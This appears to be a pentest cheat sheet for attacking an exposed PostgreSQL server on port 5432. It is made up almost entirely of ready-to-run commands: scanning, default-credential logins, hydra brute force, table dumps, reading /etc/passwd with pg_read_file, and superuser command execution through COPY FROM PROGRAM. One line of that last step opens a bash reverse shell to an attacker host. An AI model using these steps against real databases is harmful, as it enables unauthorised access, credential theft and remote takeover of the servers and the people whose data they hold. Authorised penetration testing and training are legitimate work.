# 🐘 Port 5432 — PostgreSQL is Open

> PostgreSQL — if you get superuser access, you can execute system commands.

---

## Step 1: Nmap & Connect
```bash
nmap -sC -sV -p5432 <TARGET>

# Try connecting
psql -h <TARGET> -U postgres
psql -h <TARGET> -U postgres -p 5432
```

## Step 2: Default Credentials
```
postgres:postgres
postgres:(blank)
admin:admin
```

## Step 3: Brute Force
```bash
hydra -L users.txt -P passwords.txt postgres://<TARGET>
```

## Step 4: Enumerate
```sql
-- List databases
\l

-- List tables
\dt

-- Dump a table
SELECT * FROM users;
```

## Step 5: Read Files
```sql
SELECT pg_read_file('/etc/passwd');
```

## Step 6: Command Execution (Superuser)
```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;

-- Reverse shell
COPY cmd_exec FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/<ATTACKER>/4444 0>&1"';
```

> 📖 **Detailed notes:** [[PostgreSQL|Pentest-Notes-Protocols-And-Services-Ports-5432-Postgres]]
